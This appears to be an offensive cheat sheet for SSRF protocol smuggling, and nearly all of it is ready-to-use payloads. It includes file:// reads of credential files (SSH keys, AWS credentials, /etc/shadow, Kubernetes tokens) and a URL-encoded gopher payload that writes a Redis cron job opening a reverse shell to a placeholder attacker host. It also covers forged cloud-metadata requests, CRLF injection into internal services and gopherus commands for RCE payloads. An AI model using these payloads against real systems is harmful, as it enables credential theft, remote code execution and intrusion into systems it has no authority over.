# Protocol Smuggling — file:// , gopher:// , dict:// and friends

When the fetcher accepts non-HTTP schemes (anything libcurl-backed often does, plus some Java/PHP/Ruby
clients), you can read local files and speak raw TCP to internal services — turning SSRF into LFI/RCE.

First, probe which schemes are honored:
```
file:///etc/hostname
gopher://OAST.oast.fun:80/_test         # OAST hit proves gopher reaches the network layer
dict://OAST.oast.fun:80/test
ftp://OAST.oast.fun/
```

---

## file:// — local file read (turns SSRF into LFI)

```
file:///etc/passwd
file:///etc/hostname
file:///proc/self/environ           # env vars — often secrets, AWS keys, DB creds
file:///proc/self/cmdline
file:///proc/self/cwd/               # app working dir (dir listing on some)
file:///root/.aws/credentials        # static AWS keys
file:///root/.ssh/id_rsa
file:///var/run/secrets/kubernetes.io/serviceaccount/token   # K8s SA token
file:///app/.env  file:///var/www/html/config.php  file:///etc/shadow
file://localhost/etc/passwd
file:///c:/windows/win.ini           # Windows
```
Java quirk: `file:///proc/self/cwd/` sometimes lists; `jar:`/`netdoc:` may bypass `file://` blocks.
Only viable when the SSRF is **full-read** (you get the body back) or via a renderer (`<object data="file://...">`).

---

## gopher:// — arbitrary TCP bytes (the RCE multiplier)

`gopher://HOST:PORT/_<DATA>` sends `<DATA>` as raw bytes to HOST:PORT after the `_`. URL-encode everything;
CRLF = `%0d%0a`. This lets you speak Redis/Memcached/SMTP/HTTP/FastCGI/MySQL to internal services.

### Gopher → Redis → RCE (write a cron job)
Raw Redis commands (RESP/inline both work for these):
```
FLUSHALL
SET 1 "\n\n* * * * * bash -i >& /dev/tcp/ATTACKER/4444 0>&1\n\n"
CONFIG SET dir /var/spool/cron/
CONFIG SET dbfilename root
SAVE
```
Encoded gopher payload (one line; `%0d%0a` between commands):
```
gopher://127.0.0.1:6379/_FLUSHALL%0d%0aSET%201%20%22%5Cn%5Cn*%20*%20*%20*%20*%20bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2FATTACKER%2F4444%200%3E%261%5Cn%5Cn%22%0d%0aCONFIG%20SET%20dir%20%2Fvar%2Fspool%2Fcron%2F%0d%0aCONFIG%20SET%20dbfilename%20root%0d%0aSAVE%0d%0a
```
Other Redis RCE writes: SSH `authorized_keys` (CONFIG SET dir /root/.ssh/, dbfilename authorized_keys),
or a PHP webshell into the webroot (CONFIG SET dir /var/www/html/).

### Gopher → internal HTTP (forge a full request, incl. POST/PUT for IMDSv2)
```
gopher://169.254.169.254:80/_GET%20/latest/api/token%20HTTP/1.1%0d%0aHost:169.254.169.254%0d%0a%0d%0a
# Build a PUT with the IMDSv2 TTL header:
gopher://169.254.169.254:80/_PUT%20/latest/api/token%20HTTP/1.1%0d%0aHost:169.254.169.254%0d%0aX-aws-ec2-metadata-token-ttl-seconds:21600%0d%0a%0d%0a
```
This is how you add the headers/method that plain SSRF can't — gopher lets you write the entire HTTP request.

### Gopher → other services
```
Memcached:  gopher://127.0.0.1:11211/_stats%0d%0a   /   set/get to poison cache
SMTP:       gopher://127.0.0.1:25/_HELO%20x%0d%0aMAIL%20FROM... (internal spoofed mail)
FastCGI:    gopher://127.0.0.1:9000/_  + crafted FCGI record → PHP RCE (php-fpm)
MySQL:      gopher://127.0.0.1:3306/_  (auth-less or with crafted handshake on misconfigured)
Zabbix/etcd/Consul: raw API writes
```

### gopherus (payload generator)
```bash
gopherus --exploit redis        # prints ready gopher:// for cron/ssh/webshell
gopherus --exploit fastcgi
gopherus --exploit mysql
gopherus --exploit smtp
# paste output into the SSRF param
```

---

## dict:// — banners and simple commands

```
dict://127.0.0.1:6379/INFO              # Redis INFO via dict
dict://127.0.0.1:6379/CONFIG:GET:dir
dict://127.0.0.1:11211/stats            # Memcached
dict://127.0.0.1:25/                    # SMTP banner
dict://127.0.0.1:22/                    # SSH banner (service fingerprint)
```
`dict://` is great for **service fingerprinting** in semi-blind SSRF (banner appears in error/response).

---

## ftp:// ldap:// tftp:// netdoc:// jar:

```
ftp://ATTACKER/         # OOB egress confirmation; FTP bounce on legacy
ldap://127.0.0.1:389/   # internal LDAP probe
tftp://ATTACKER/x       # UDP-based OOB
jar:http://ATTACKER!/   # Java — fetch + sometimes bypass scheme filters
netdoc:/etc/passwd      # Java alt to file://
```

---

## CRLF INJECTION (header/request smuggling inside the URL)

If the client doesn't strip CR/LF, inject into the upstream request:
```
http://127.0.0.1:6379/%0d%0aSET%20k%20v%0d%0a          # smuggle Redis cmd via HTTP client
http://internal/%0d%0aHost:evil%0d%0aX-Injected:1
```
Encodings to try when `%0d%0a` is filtered: `%0a`, `%23%0d%0a`, `%E5%98%8A%E5%98%8D` (unicode CR/LF), `\r\n`.

---

## WHICH SCHEME FOR WHICH GOAL

| Goal | Scheme |
|------|--------|
| Read local file (full-read SSRF) | `file://` |
| RCE via internal Redis/FastCGI | `gopher://` |
| Add headers/method (IMDSv2 PUT) | `gopher://` (forge full HTTP request) |
| Fingerprint internal service (semi-blind) | `dict://` |
| OOB egress confirmation | `ftp://`, `tftp://`, `gopher://OAST` |
| Bypass `file://` block on Java | `netdoc:`, `jar:` |

> **Caveat**: most modern HTTP clients are HTTP(S)-only — these schemes work on libcurl-backed fetchers,
> some Java `URL` consumers, and PHP `fopen`/cURL wrappers. Probe with an OAST gopher first to confirm the
> scheme is even honored before crafting complex payloads.
